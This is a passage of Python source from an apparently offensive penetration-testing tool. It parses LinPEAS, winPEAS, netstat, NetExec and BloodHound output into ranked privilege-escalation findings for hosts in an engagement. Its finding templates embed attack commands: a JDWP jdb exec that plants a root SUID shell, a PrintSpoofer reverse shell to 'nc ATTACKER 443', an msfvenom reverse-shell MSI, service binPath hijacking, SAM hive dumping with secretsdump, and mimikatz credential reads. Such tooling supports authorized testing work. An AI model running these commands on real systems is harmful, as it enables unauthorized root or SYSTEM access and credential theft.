                + ", ".join(f"{k.cve} ({k.title})" for k in patched)
            )
        if mism:
            body.append(
                "\nLower priority — tagged for a different distro/version. The tags are "
                "illustrative, so confirm the real kernel range before dismissing one: "
                + ", ".join(f"{k.cve} ({k.title})" for k in mism)
            )
        urls = [f"- {k.cve}: {k.url}" for k in likely if k.url]
        steps = (
            "Each is a lead, not proof — distro backports often patch without bumping the "
            "version, and several need unprivileged user namespaces. Confirm the running "
            "kernel and build the PoC on a matching box.\n\nPoC download URLs:\n" + "\n".join(urls)
            if urls else None
        )
        # High only when a well-matched entry is also linux-exploit-suggester's
        # stronger "probable"; otherwise these stay medium.
        strong = any(k.likely for k in likely)
        added += _upsert_finding(
            session, engagement_id, host_id,
            "Kernel privesc candidates (linux-exploit-suggester)",
            Severity.high if strong else Severity.medium,
            "\n".join(body),
            steps,
        )

    # A JDWP debug agent on a socket: attach jdb and you run code as the process
    # owner. LinPEAS only prints it in the ps dump, so it is easy to walk past —
    # but a root-owned one is a direct local root.
    if parsed.debug_processes:
        roots = parsed.root_debug_processes
        rows = []
        for p in parsed.debug_processes:
            where = f"port {p.port}" if p.port else "a dt_socket"
            if p.bind:
                where += f" (bind {p.bind})"
            rows.append(f"- {p.user} (pid {p.pid}) — JDWP on {where}: {p.command}")
        owner = "root" if roots else "a service account"
        port = next((p.port for p in parsed.debug_processes if p.port), "8000")
        added += _upsert_finding(
            session, engagement_id, host_id,
            "Exposed Java debug port (JDWP)",
            Severity.critical if roots else Severity.high,
            f"A Java process is running with the JDWP debug agent listening on a socket, owned "
            f"by {owner}. Anyone who can reach the port executes code in that process via jdb — "
            f"a direct local root when it runs as root:\n" + "\n".join(rows)
            + "\n\nCheck the bind address in the socket list: 127.0.0.1 means it is reachable "
            "from a local shell or an SSH/port-forward pivot; 0.0.0.0 means it is remotely "
            "exploitable with no foothold.",
            "Attach the Java debugger and have the process run commands for you (as root if it "
            "is root-owned):\n"
            f"  jdb -attach 127.0.0.1:{port}\n"
            "  stop in java.net.ServerSocket.accept     # a method the app is sure to hit\n"
            "  # trigger it from another shell (e.g. connect to the app's own port), then at\n"
            "  # the breakpoint drop a root SUID shell:\n"
            '  print java.lang.Runtime.getRuntime().exec("/bin/cp /bin/bash /tmp/rootbash")\n'
            '  print java.lang.Runtime.getRuntime().exec("/bin/chmod 4755 /tmp/rootbash")\n'
            "  /tmp/rootbash -p                         # back on the shell: root",
        )

    # SUID hints are printed generically by LinPEAS; narrow each to the CVEs
    # whose kernel range / distro actually fit this host. Hints that fire only
    # below a package version LinPEAS can't see (snap-confine's snapd<2.37) are
    # split off into a separate "verify the version" finding rather than ranked
    # as confirmed roots — otherwise snap-confine, SUID on every Ubuntu, reads
    # as a high on a box whose snapd is years past the vulnerable range.
    suid_rows = []
    gated_rows = []
    for s in parsed.suid_hints:
        segs = s.applicable(kernel, distro)
        if segs:
            cves = ", ".join(dict.fromkeys(cve for _, cve in segs))
            suid_rows.append(f"- {s.path}  →  {cves}")
        for name, cve in s.version_gated(kernel, distro):
            bound = SuidHint.version_bound(name)
            note = f" (needs {bound})" if bound else ""
            gated_rows.append(f"- {s.path}  →  {cve}{note}")
    if suid_rows:
        added += _upsert_finding(
            session, engagement_id, host_id,
            "SUID binaries with known exploits",
            Severity.high,
            f"SUID root binaries whose known exploit fits {os_label} "
            "(hints for other kernels/distros were dropped):\n" + "\n".join(suid_rows),
            "Check each against GTFOBins / the named CVE. pkexec (CVE-2021-4034 PwnKit) is a "
            "reliable local root when the polkit version lines up.",
        )
    if gated_rows:
        added += _upsert_finding(
            session, engagement_id, host_id,
            "SUID exploit hints to verify (version-dependent)",
            Severity.low,
            "LinPEAS flags these SUID binaries by name, but the exploit only works below a "
            "package version it doesn't report. On " + os_label + " they are probably patched "
            "(the SUID binary just exists on every box); confirm the installed version before "
            "chasing one:\n" + "\n".join(gated_rows),
            "Get the real package version (dpkg -l / rpm -q, or snap list snapd) and compare it "
            "to the bound shown. Drop the lead if the installed version is at or above the fix.",
        )

    dangerous = parsed.dangerous_capabilities
    if dangerous:
        lines = [f"- {c.path}  {c.caps}" for c in dangerous]
        added += _upsert_finding(
            session, engagement_id, host_id,
            "Files with dangerous capabilities",
            Severity.high,
            "File capabilities that can be abused for privilege escalation:\n" + "\n".join(lines),
            "Look each binary up on GTFOBins for its capability (e.g. cap_setuid, "
            "cap_dac_read_search) to read protected files or run code as root.",
        )

    if parsed.sudo_rights:
        added += _upsert_finding(
            session, engagement_id, host_id,
            "Sudo rights available (sudo -l)",
            Severity.high,
            "The current user has sudo entitlements:\n"
            + "\n".join(f"- {r}" for r in parsed.sudo_rights),
            "Check each allowed command on GTFOBins for a shell escape; a NOPASSWD entry "
            "needs no password.",
        )

    return added


def import_linpeas(
    session: Session,
    engagement_id: int,
    raw: str,
    filename: str | None = None,
    host_id: int | None = None,
) -> ScanImport:
    """Pull the privesc signal out of a LinPEAS scan taken on a Linux host.

    `host_id` is the box LinPEAS ran on; without it the host is matched (or
    created) from the `inet` addresses in the output. The host's OS is read from
    the kernel/distro banner and updated on the host (on-box enumeration beats an
    nmap guess), then used to narrow the leads to this kernel/distro: kernel LPE
    candidates, SUID binaries with a known exploit, an exposed JDWP debug port,
    dangerous file capabilities, and any `sudo -l` rights become findings, so the
    150 KB of colour-coded output collapses to a readable, ranked shortlist.
    Findings use a fixed title each, so re-importing a later scan refreshes them
    in place.
    """
    parsed = parse_linpeas(raw)
    if not parsed.is_linpeas:
        raise ValueError(
            "doesn't look like LinPEAS output (no kernel/OS banner or exploit section found)"
        )

    host = session.get(Host, host_id) if host_id else None
    if host is not None and host.engagement_id != engagement_id:
        host = None
    created = 0
    if host is None:
        known = {
            h.ip: h for h in session.exec(
                select(Host).where(
                    Host.engagement_id == engagement_id, Host.ip.in_(parsed.local_ips)
                )
            ).all()
        } if parsed.local_ips else {}
        if known:
            host = next(known[ip] for ip in parsed.local_ips if ip in known)
        elif parsed.local_ips:
            host, is_new = _get_or_create_host(session, engagement_id, parsed.local_ips[0])
            created += is_new
        else:
            raise ValueError("couldn't tell which host this ran on; pick it under 'Ran on'")

    host.status = HostStatus.alive
    host.last_seen = datetime.now(timezone.utc)
    if parsed.hostname and not host.hostname:
        host.hostname = parsed.hostname
    # The scan ran on the box, so its OS reading is authoritative: update it
    # even if an earlier (e.g. nmap-guessed) value is already stored.
    os_changed = bool(parsed.os_summary) and host.os != parsed.os_summary
    if parsed.os_summary:
        host.os = parsed.os_summary
    session.add(host)
    session.flush()

    findings_added = _linpeas_findings(session, engagement_id, host.id, parsed)

    # Count the leads the detected OS actually kept, not the raw hint counts.
    kbuild = parsed.kernel_build
    kept_kernel = sum(
        1 for k in parsed.kernel_exploits
        if k.verdict(parsed.distro_name, parsed.distro_version, kbuild) == "fits"
    )
    kept_suid = sum(
        1 for s in parsed.suid_hints if s.applicable(parsed.kernel_version, parsed.distro_name)
    )
    bits = []
    if parsed.os_summary:
        bits.append(f"OS {parsed.os_summary}" + (" (updated)" if os_changed else ""))
    if parsed.sudo_version:
        bits.append(f"sudo {parsed.sudo_version}")
    bits.append(f"{kept_kernel}/{len(parsed.kernel_exploits)} kernel LPE candidate(s) fit this OS")
    bits.append(f"{kept_suid} SUID exploit hint(s) after narrowing")
    if parsed.debug_processes:
        nroot = len(parsed.root_debug_processes)
        bits.append(
            f"{len(parsed.debug_processes)} JDWP debug port(s)"
            + (f" ({nroot} as root)" if nroot else "")
        )
    if parsed.dangerous_capabilities:
        bits.append(f"{len(parsed.dangerous_capabilities)} dangerous capability file(s)")
    if parsed.sudo_rights:
        bits.append(f"{len(parsed.sudo_rights)} sudo right(s)")
    summary = (
        f"LinPEAS on {host.hostname or host.ip}: " + "; ".join(bits)
        + f". {findings_added} finding(s) added/refreshed."
    )

    record = ScanImport(
        engagement_id=engagement_id,
        tool="linpeas",
        vantage_host_id=host.id,  # ran on this host; not a pivot
        filename=filename,
        raw=raw,
        summary=summary,
        hosts_created=created,
        hosts_updated=0 if created else 1,
    )
    session.add(record)
    session.commit()
    session.refresh(record)
    return record


def _winpeas_findings(
    session: Session, engagement_id: int, host_id: int, parsed: WinpeasResult
) -> int:
    """Turn the parsed winPEAS leads into per-host findings. Returns the number
    of new findings added (re-import refreshes the rest in place)."""
    added = 0

    # Token privileges that take a user shell to SYSTEM. SeImpersonate and the
    # token-forging rights are a one-step SYSTEM (Potato / forged token), so
    # they are critical; the file/registry and driver rights need a second move
    # (stage a payload, load a driver), so they are high.
    dangerous = parsed.dangerous_privileges
    if dangerous:
        direct = {
            "SeImpersonatePrivilege", "SeAssignPrimaryTokenPrivilege",
            "SeDebugPrivilege", "SeTcbPrivilege", "SeCreateTokenPrivilege",
        }
        rows = []
        for p in dangerous:
            state = "enabled" if p.enabled else "present but disabled (the holder enables it itself)"
            rows.append(f"- {p.name} ({state}): {p.abuse}")
        one_step = any(p.name in direct for p in dangerous)
        steps = None
        if any(p.name in ("SeImpersonatePrivilege", "SeAssignPrimaryTokenPrivilege") for p in dangerous):
            steps = (
                "SeImpersonate -> SYSTEM with a Potato (needs no password):\n"
                "  PrintSpoofer.exe -i -c cmd      # or GodPotato / JuicyPotatoNG\n"
                "  # for a shell back: PrintSpoofer.exe -c \"nc ATTACKER 443 -e cmd\""
            )
        elif any(p.name == "SeBackupPrivilege" for p in dangerous):
            steps = (
                "SeBackup -> dump the hives and extract hashes offline:\n"
                "  reg save HKLM\\SAM sam.hive\n"
                "  reg save HKLM\\SYSTEM system.hive\n"
                "  impacket-secretsdump -sam sam.hive -system system.hive LOCAL"
            )
        added += _upsert_finding(
            session, engagement_id, host_id,
            "Dangerous token privileges (local SYSTEM)",
            Severity.critical if one_step else Severity.high,
            "The current user's token holds privileges that escalate to SYSTEM:\n"
            + "\n".join(rows),
            steps,
        )

    if parsed.always_install_elevated:
        added += _upsert_finding(
            session, engagement_id, host_id,
            "AlwaysInstallElevated (MSI runs as SYSTEM)",
            Severity.high,
            "AlwaysInstallElevated is set in both HKLM and HKCU, so any user can "
            "install an .msi that runs as SYSTEM.",
            "Build and run a payload MSI:\n"
            "  msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=443 -f msi -o evil.msi\n"
            "  msiexec /quiet /qn /i evil.msi",
        )

    svcs = parsed.config_modifiable_services
    if svcs:
        rows = [f"- {s.name}: {s.perms} ({s.actions})" for s in svcs]
        added += _upsert_finding(
            session, engagement_id, host_id,
            "Modifiable service configuration (SYSTEM)",
            Severity.high,
            "The current user can rewrite the configuration of these services. A "
            "service runs as its configured account (usually LocalSystem), so "
            "pointing its binary path at your command runs it as SYSTEM:\n"
            + "\n".join(rows),
            "Repoint the binary and restart the service (example for the first):\n"
            f'  sc config {svcs[0].name} binPath= "C:\\Windows\\Temp\\rev.exe"\n'
            f"  sc stop {svcs[0].name} & sc start {svcs[0].name}\n"
            "  # restore the original binPath afterwards.",
        )

    al = parsed.autologon
    if al:
        who = "\\".join(x for x in (al.domain, al.username) if x) or al.username or "?"
        if al.usable:
            body = (
                f"AutoLogon stores a reusable plaintext credential in the registry:\n"
                f"- {who} : {al.password}"
            )
            sev = Severity.high
            steps = "Validate and reuse it (it may be a local admin or a domain account):\n  nxc smb <targets> -u '" + (al.username or "") + "' -p '" + al.password + "'"
        else:
            body = (
                "AutoLogon is configured and winPEAS read the account but no "
                f"DefaultPassword value (it may be stored as an LSA secret):\n- {who}\n\n"
                "Dump LSA secrets as SYSTEM (lsadump::secrets / secretsdump) to recover "
                "the password, and treat the account as a spray / reuse target meanwhile."
            )
            sev = Severity.medium
            steps = None
        added += _upsert_finding(
            session, engagement_id, host_id,
            "AutoLogon credentials in the registry", sev, body, steps,
        )

    if parsed.wdigest_enabled:
        added += _upsert_finding(
            session, engagement_id, host_id,
            "WDigest stores plaintext credentials in LSASS",
            Severity.medium,
            "UseLogonCredential is set, so WDigest keeps interactive users' "
            "plaintext passwords in LSASS memory. With SYSTEM/admin on this host "
            "they can be read directly (no cracking).",
            "Dump them once you have admin/SYSTEM:\n"
            "  sekurlsa::wdigest   (mimikatz)\n"
            "  # or force a fresh interactive logon and read it from LSASS.",
        )

    if parsed.ntlm_hashes:
        rows = []
        for h in parsed.ntlm_hashes:
            rows.append(f"- {h.version} for {h.username or '?'} (hashcat -m {h.hashcat_mode}):\n  {h.hash}")
        added += _upsert_finding(
            session, engagement_id, host_id,
            "Captured NetNTLM response (crackable)",
            Severity.medium,
            "winPEAS captured a NetNTLM challenge/response for the current user. "
            "It is not usable as-is, but cracks to the plaintext offline or can be "
            "relayed to a host without SMB signing:\n" + "\n".join(rows),
            "Crack it:\n"
            f"  hashcat -m {parsed.ntlm_hashes[0].hashcat_mode} hash.txt rockyou.txt",
        )

    exes = parsed.writable_exes
    if exes:
        rows = [f"- {w.path}  ({w.rights})" for w in exes]
        added += _upsert_finding(
            session, engagement_id, host_id,
            "Writable executables in non-default folders",
            Severity.low,
            "The current user can overwrite these executables. If a service, "
            "scheduled task or another user runs one, replacing it runs your code "
            "in that context:\n" + "\n".join(rows),
            "Find out what runs each (services, scheduled tasks, autoruns). If "
            "something privileged does, back up the original, drop your payload in "
            "its place, and trigger it.",
        )

    return added


def import_winpeas(
    session: Session,
    engagement_id: int,
    raw: str,
    filename: str | None = None,
    host_id: int | None = None,
) -> ScanImport:
    """Pull the privesc signal out of a winPEAS scan taken on a Windows host.

    The Windows counterpart to import_linpeas. `host_id` is the box winPEAS ran
    on; without it the host is matched (or created) from the interface addresses
    in the output. The host's OS/hostname/domain are read from the system banner
    (on-box enumeration beats an nmap guess), then the leads become ranked, per-
    host findings: dangerous token privileges, AlwaysInstallElevated, services
    whose config you can rewrite, AutoLogon credentials, WDigest-in-LSASS,
    captured NetNTLM hashes and writable executables. A stored AutoLogon plaintext
    is also saved as a credential. Findings use a fixed title each, so re-importing
    a later scan refreshes them in place.
    """
    parsed = parse_winpeas(raw)
    if not parsed.is_winpeas:
        raise ValueError(
            "doesn't look like winPEAS output (no system banner or privilege section found)"
        )

    host = session.get(Host, host_id) if host_id else None
    if host is not None and host.engagement_id != engagement_id:
        host = None
    created = 0
    if host is None:
        known = {
            h.ip: h for h in session.exec(
                select(Host).where(
                    Host.engagement_id == engagement_id, Host.ip.in_(parsed.local_ips)
                )
            ).all()
        } if parsed.local_ips else {}
        if known:
            host = next(known[ip] for ip in parsed.local_ips if ip in known)
        elif parsed.local_ips:
            host, is_new = _get_or_create_host(session, engagement_id, parsed.local_ips[0])
            created += is_new
        else:
            raise ValueError("couldn't tell which host this ran on; pick it under 'Ran on'")

    host.status = HostStatus.alive
    host.last_seen = datetime.now(timezone.utc)
    if parsed.hostname and not host.hostname:
        host.hostname = parsed.hostname
    if parsed.domain and not host.domain:
        host.domain = parsed.domain
    # The scan ran on the box, so its OS reading is authoritative: update it
    # even if an earlier (e.g. nmap-guessed) value is already stored.
    os_changed = bool(parsed.os_summary) and host.os != parsed.os_summary
    if parsed.os_summary:
        host.os = parsed.os_summary
    session.add(host)
    session.flush()

    # A stored AutoLogon plaintext is a directly usable credential: record it,
    # merging on username+domain so a re-import doesn't duplicate it.
    creds_added = 0
    al = parsed.autologon
    if al and al.password and al.username:
        existing = session.exec(
            select(Credential).where(
                Credential.engagement_id == engagement_id,
                func.lower(Credential.username) == al.username.lower(),
                func.lower(Credential.domain) == al.domain.lower() if al.domain
                else Credential.domain.is_(None),
            )
        ).first()
        if existing is None:
            session.add(Credential(
                engagement_id=engagement_id,
                domain=al.domain,
                username=al.username,
                secret_encrypted=encrypt_secret(al.password),
                secret_type=SecretType.password,
                source=CredentialSource.dump,
                validated=True,
                notes=f"AutoLogon on {host.hostname or host.ip} (winPEAS)",
            ))
            creds_added += 1

    findings_added = _winpeas_findings(session, engagement_id, host.id, parsed)

    bits = []
    if parsed.os_summary:
        bits.append(f"OS {parsed.os_summary}" + (" (updated)" if os_changed else ""))
    if parsed.dangerous_privileges:
        bits.append(f"{len(parsed.dangerous_privileges)} dangerous token privilege(s)")
    if parsed.always_install_elevated:
        bits.append("AlwaysInstallElevated")
    if parsed.config_modifiable_services:
        bits.append(f"{len(parsed.config_modifiable_services)} modifiable service config(s)")
    if al:
        bits.append("AutoLogon creds" + (" (with password)" if al.usable else ""))
    if parsed.wdigest_enabled:
        bits.append("WDigest plaintext in LSASS")
    if parsed.ntlm_hashes:
        bits.append(f"{len(parsed.ntlm_hashes)} NetNTLM hash(es)")
    if parsed.writable_exes:
        bits.append(f"{len(parsed.writable_exes)} writable exe(s)")
    if not bits:
        bits.append("no privesc leads recognised")
    summary = (
        f"winPEAS on {host.hostname or host.ip}: " + "; ".join(bits)
        + f". {findings_added} finding(s) added/refreshed"
        + (f", {creds_added} credential(s) added" if creds_added else "") + "."
    )

    record = ScanImport(
        engagement_id=engagement_id,
        tool="winpeas",
        vantage_host_id=host.id,  # ran on this host; not a pivot
        filename=filename,
        raw=raw,
        summary=summary,
        hosts_created=created,
        hosts_updated=0 if created else 1,
    )
    session.add(record)
    session.commit()
    session.refresh(record)
    return record


NETSTAT_BANNER = "netstat:"  # banners we write; exploit hints treat these as "no product detected"


def import_netstat(
    session: Session,
    engagement_id: int,
    raw: str,
    filename: str | None = None,
    host_id: int | None = None,
    add_peers: bool = False,
) -> ScanImport:
    """Record a host's listening ports from netstat / ss output taken on it.

    For when nmap can't run (no route, no tooling, firewall). `host_id` is the
    box the command ran on; without it the host is found, or created, from the
    addresses in the output. Listening sockets become its open ports, filling
    gaps only: ports an nmap scan already described keep that data. A port bound
    only to loopback is stored with state "localhost" (reach it with a port
    forward). With `add_peers`, hosts this box has connections with are added
    too, as reachable through it, along with the server ports seen on them.
    """
    parsed = parse_netstat(raw)
    if not parsed.listeners and not parsed.connections:
        raise ValueError("no netstat / ss socket lines found")

    host = session.get(Host, host_id) if host_id else None
    if host is not None and host.engagement_id != engagement_id:
        host = None
    created = 0
    if host is None:
        if not parsed.local_ips:
            raise ValueError("couldn't tell which host this ran on; pick it under 'Ran on'")
        # Prefer an address already in the engagement, else the busiest one.
        known = {
            h.ip: h for h in session.exec(
                select(Host).where(Host.engagement_id == engagement_id, Host.ip.in_(parsed.local_ips))
            ).all()
        }
        ip = next((a for a in parsed.local_ips if a in known), parsed.local_ips[0])
        host, is_new = _get_or_create_host(session, engagement_id, ip)
        created += is_new
    host.status = HostStatus.alive
    host.last_seen = datetime.now(timezone.utc)
    own_ips = set(parsed.local_ips) | {host.ip}

    # Other addresses this box owns: a second NIC is a route into another network.
    other_ips = [a for a in parsed.local_ips if a != host.ip]
    if other_ips:
        line = "netstat: also has address " + ", ".join(other_ips) + " (another network interface: possible pivot)"
        if line not in (host.notes or ""):
            host.notes = f"{host.notes}\n{line}" if host.notes else line
    session.add(host)

    existing = {(s.port, s.protocol): s for s in host.services}
    ports_added = ports_filled = local_only = 0
    for lst in parsed.listeners:
        state = "localhost" if lst.scope == "loopback" else "open"
        local_only += state == "localhost"
        bits = [f"PID {lst.pid}" if lst.pid else None, lst.program]
        if lst.scope == "loopback":
            bits.append("only on " + ", ".join(sorted(lst.addresses)) + ": needs a port forward")
        elif lst.scope == "specific":
            off_host = sorted(a for a in lst.addresses if a not in (host.ip, "*"))
            if off_host:
                bits.append("only on " + ", ".join(off_host))
        banner = f"{NETSTAT_BANNER} " + ", ".join(b for b in bits if b) if any(bits) else NETSTAT_BANNER
        svc = existing.get((lst.port, lst.proto))
        if svc is None:
            session.add(Service(host_id=host.id, port=lst.port, protocol=lst.proto, state=state, banner=banner))
            ports_added += 1
        elif not svc.banner and not svc.product:
            svc.banner = banner  # nmap saw the port but not what it is; the PID helps
            session.add(svc)
            ports_filled += 1

    peers: dict[str, set[int]] = {}  # remote IP -> server ports seen on it
    inbound: dict[str, set[int]] = {}  # remote IP -> our ports it connects in to
    for c in parsed.connections:
        if c.remote_ip in own_ips:
            continue
        ports = peers.setdefault(c.remote_ip, set())
        if any(l.port == c.local_port and l.proto == c.proto for l in parsed.listeners):
            inbound.setdefault(c.remote_ip, set()).add(c.local_port)  # a client of ours
        else:
            ports.add(c.remote_port)  # outbound: the peer serves on remote_port

    def describe(ip: str) -> str:
        parts = []
        if peers[ip]:
            parts.append("serves " + ", ".join(f":{p}" for p in sorted(peers[ip])))
        if inbound.get(ip):
            parts.append("connects in to " + ", ".join(f":{p}" for p in sorted(inbound[ip])))
        return f"{ip} ({'; '.join(parts)})" if parts else ip

    summary_bits = [
        f"{len(parsed.listeners)} listening port(s) on {host.ip}: {ports_added} new, {ports_filled} filled in",
    ]
    if local_only:
        summary_bits.append(f"{local_only} bound to localhost only")
    if other_ips:
        summary_bits.append("also has address " + ", ".join(other_ips))
    if peers:
        summary_bits.append("talks to " + ", ".join(describe(ip) for ip in sorted(peers, key=ipaddress_key)))

    record = ScanImport(
        engagement_id=engagement_id,
        tool="netstat",
        vantage_host_id=host.id,  # ran on this host; peers are reached through it
        filename=filename,
        raw=raw,
        summary="",
        hosts_created=created,
        hosts_updated=0 if created else 1,
    )
    session.add(record)
    session.flush()

    if add_peers:
        peers_added = 0
        for ip, ports in peers.items():
            peer, is_new = _get_or_create_host(session, engagement_id, ip)
            peers_added += is_new
            record.hosts_created += is_new
            peer.status = HostStatus.alive
            have = {(s.port, s.protocol) for s in peer.services}
            for port in sorted(ports):
                if (port, "tcp") not in have:
                    session.add(Service(host_id=peer.id, port=port, protocol="tcp", state="open",
                                        banner=f"{NETSTAT_BANNER} seen from {host.ip}"))
            session.add(peer)
            _record_reach(session, engagement_id, peer.id, host.id, record.id)
        summary_bits.append(f"{peers_added} neighbour host(s) added")

    record.summary = "; ".join(summary_bits) + "."
    session.add(record)
    session.commit()
    session.refresh(record)
    return record


def ipaddress_key(ip: str) -> tuple:
    """Sort key that orders IPs numerically (IPv4 before IPv6), anything unparsable last."""
    try:
        addr = ipaddress.ip_address(ip)
        return (0, addr.version, int(addr), "")
    except ValueError:
        return (1, 0, 0, ip)


def import_nxc_users(
    session: Session,
    engagement_id: int,
    raw: str,
    filename: str | None = None,
    default_domain: str | None = None,
) -> tuple[int, int, int]:
    """Merge a NetExec user listing into the engagement's DomainUser inventory.

    Accounts are matched case-insensitively on (domain, username); a re-upload
    updates an existing row only where it fills in a blank field, so repeatedly
    importing the same export is harmless and later runs enrich earlier ones.

    `default_domain` is applied to every parsed account the export carried no
    domain for (a plain list, or a table with no `(domain:...)` banner); an
    account that already has an explicit `DOMAIN\\` domain keeps it.

    Returns (created, updated, parsed) so the caller can report the result.
    """
    parsed = parse_nxc_users(raw)
    if default_domain:
        for pu in parsed:
            if not pu.domain:
                pu.domain = default_domain
    existing = session.exec(
        select(DomainUser).where(DomainUser.engagement_id == engagement_id)
    ).all()
    index = {((u.domain or "").lower(), u.username.lower()): u for u in existing}

    created = updated = 0
    for pu in parsed:
        key = ((pu.domain or "").lower(), pu.username.lower())
        cur = index.get(key)
        if cur is None:
            cur = DomainUser(
                engagement_id=engagement_id,
                domain=pu.domain,
                username=pu.username,
                rid=pu.rid,
                description=pu.description,
                bad_pwd_count=pu.bad_pwd_count,
                last_pw_set=pu.last_pw_set,
                source="nxc",
            )
            session.add(cur)
            index[key] = cur
            created += 1
            continue
        changed = False
        if cur.domain is None and pu.domain:
            cur.domain, changed = pu.domain, True
        if cur.rid is None and pu.rid is not None:
            cur.rid, changed = pu.rid, True
        if not cur.description and pu.description:
            cur.description, changed = pu.description, True
        if cur.bad_pwd_count is None and pu.bad_pwd_count is not None:
            cur.bad_pwd_count, changed = pu.bad_pwd_count, True
        if not cur.last_pw_set and pu.last_pw_set:
            cur.last_pw_set, changed = pu.last_pw_set, True
        if changed:
            session.add(cur)
            updated += 1

    session.commit()
    return created, updated, len(parsed)


def _dom_key(domain: str | None) -> str:
    """Comparable domain key: first label, lowercased (so FQDN/NetBIOS collapse)."""
    return (domain or "").split(".", 1)[0].strip().lower()


def import_roast(
    session: Session,
    engagement_id: int,
    raw: str,
    filename: str | None = None,
    default_domain: str | None = None,
) -> tuple[int, int, int]:
    """Attach NetExec Kerberoast / AS-REP hashes to the matching DomainUser rows.

    Each hash carries its principal and realm, which are matched against the
    enumerated accounts on (domain, username), case- and NetBIOS/FQDN-
    insensitively. A matched account is annotated in place; an account not seen
    before is created so the result isn't lost. The crackable hash is stored
    encrypted, and the SPN (for Kerberoast) is kept as plain metadata.

    Returns (matched, created, parsed).
    """
    parsed = parse_roast(raw)
    existing = session.exec(
        select(DomainUser).where(DomainUser.engagement_id == engagement_id)
    ).all()
    index = {(_dom_key(u.domain), u.username.lower()): u for u in existing}

    matched = created = 0
    for pr in parsed:
        domain = pr.realm or default_domain
        key = (_dom_key(domain), pr.username.lower())
        cur = index.get(key)
        if cur is None:
            cur = DomainUser(
                engagement_id=engagement_id,
                domain=domain,
                username=pr.username,
                source="nxc",
            )
            session.add(cur)
            session.flush()
            index[key] = cur
            created += 1
        else:
            matched += 1
        if pr.roast_type == "kerberoast":
            cur.kerberoast_encrypted = encrypt_secret(pr.hash)
            if pr.spn:
                cur.spn = pr.spn
        else:
            cur.asrep_encrypted = encrypt_secret(pr.hash)
        session.add(cur)

    session.commit()
    return matched, created, len(parsed)


def import_groups(
    session: Session,
    engagement_id: int,
    raw: str,
    filename: str | None = None,
    default_domain: str | None = None,
    group_hint: str | None = None,
) -> tuple[int, int, int]:
    """Store NetExec group-membership edges for the engagement.

    Handles the ``groupmembership`` module output directly; for a ``--groups
    "<group>"`` member list, pass `group_hint` (the output omits the group
    name). `default_domain` fills in when no `(domain:...)` banner is present.
    Edges de-duplicate on (domain, group, member), so re-importing is safe.

    Returns (added, groups, members): new edges stored, and the distinct group
    and member counts seen in this file.
    """
    parsed = parse_groups(raw, group_hint=group_hint)
    existing = session.exec(
        select(GroupMembership).where(GroupMembership.engagement_id == engagement_id)
    ).all()
    seen = {
        (_dom_key(e.domain), e.group_name.lower(), e.member.lower()) for e in existing
    }

    added = 0
    groups: set[str] = set()
    members: set[str] = set()
    for pm in parsed:
        domain = pm.domain or default_domain
        groups.add(pm.group.lower())
        members.add(pm.member.lower())
        key = (_dom_key(domain), pm.group.lower(), pm.member.lower())
        if key in seen:
            continue
        seen.add(key)
        session.add(
            GroupMembership(
                engagement_id=engagement_id,
                domain=domain,
                group_name=pm.group,
                member=pm.member,
                source="nxc",
            )
        )
        added += 1

    session.commit()
    return added, len(groups), len(members)


def import_ldap_query(
    session: Session,
    engagement_id: int,
    raw: str,
    filename: str | None = None,
    default_domain: str | None = None,
) -> tuple[int, int, int, int]:
    """Import NetExec ``--query`` output and attach it to the matching accounts.

    Each returned object is matched to a DomainUser by (domain, sAMAccountName)
    — the sAMAccountName attribute if the query returned it, else the DN's CN —
    creating the account if it isn't in the inventory yet. ``memberOf`` becomes
    group memberships (so it shows in the Groups column); every other returned
    attribute, including the DC-computed effective write permissions
    (``allowedAttributesEffective`` etc.), is stored on the account as JSON and
    merged with anything already there.

    Returns (matched, created, groups_added, attrs_updated).
    """
    objects = parse_ldap_query(raw)
    users = session.exec(
        select(DomainUser).where(DomainUser.engagement_id == engagement_id)
    ).all()
    uindex = {(_dom_key(u.domain), u.username.lower()): u for u in users}
    gms = session.exec(
        select(GroupMembership).where(GroupMembership.engagement_id == engagement_id)
    ).all()
    gseen = {(_dom_key(e.domain), e.group_name.lower(), e.member.lower()) for e in gms}

    matched = created = groups_added = attrs_updated = 0
    for obj in objects:
        # Case-insensitive view of the returned attributes.
        attrs_ci = {k.lower(): (k, v) for k, v in obj.attrs.items()}
        sam = attrs_ci.get("samaccountname")
        username = (sam[1][0] if sam and sam[1] else None) or obj.cn
        if not username:
            continue
        domain = obj.domain or default_domain
        key = (_dom_key(domain), username.lower())

        user = uindex.get(key)
        if user is None:
            user = DomainUser(
                engagement_id=engagement_id, domain=domain, username=username, source="nxc"
            )
            session.add(user)
            session.flush()
            uindex[key] = user
            created += 1
        else:
            matched += 1

        # memberOf -> group memberships (shown in the Groups column).
        member_of = attrs_ci.get("memberof")
        if member_of:
            for dn in member_of[1]:
                group = _cn_from_dn(dn) or dn
                gkey = (_dom_key(domain), group.lower(), username.lower())
                if gkey in gseen:
                    continue
                gseen.add(gkey)
                session.add(
                    GroupMembership(
                        engagement_id=engagement_id,
                        domain=domain,
                        group_name=group,
                        member=username,
                        source="nxc",
                    )
                )
                groups_added += 1

        # Every other attribute is stored on the account (merged with existing).
        stored = {}
        if user.ldap_attrs:
            try:
                stored = json.loads(user.ldap_attrs)
            except ValueError:
                stored = {}
        changed = False
        for lk, (orig_key, values) in attrs_ci.items():
            if lk in ("memberof", "samaccountname") or not values:
                continue
            stored[orig_key] = values
            changed = True
        if changed:
            user.ldap_attrs = json.dumps(stored)
            session.add(user)
            attrs_updated += 1

    session.commit()
    return matched, created, groups_added, attrs_updated


def import_bloodhound(
    session: Session,
    engagement_id: int,
    data: bytes,
    filename: str | None = None,
) -> tuple[int, int, str | None]:
    """Invert a BloodHound collection's ACLs into AclFinding rows.

    A collection is a point-in-time snapshot of the directory, so the import
    *replaces* the engagement's existing findings rather than merging — a
    re-run with fresh collection data should leave exactly what the new zip
    describes, with nothing stale carried over.

    Returns (total_findings, notable_findings, domain), where *notable* counts
    the findings whose holder is not a built-in tier-0 admin — the ones worth an
    operator's attention.
    """
    result = parse_bloodhound_zip(data)

    # Replace: clear the prior snapshot for this engagement first.
    for old in session.exec(
        select(AclFinding).where(AclFinding.engagement_id == engagement_id)
    ).all():
        session.delete(old)

    notable = 0
    for f in result.findings:
        if not f.default_privileged:
            notable += 1
        session.add(
            AclFinding(
                engagement_id=engagement_id,
                principal_name=f.principal_name,
                principal_type=f.principal_type,
                principal_sid=f.principal_sid,
                right=f.right,
                impact=f.impact,
                inherited=f.inherited,
                target_name=f.target_name,
                target_type=f.target_type,
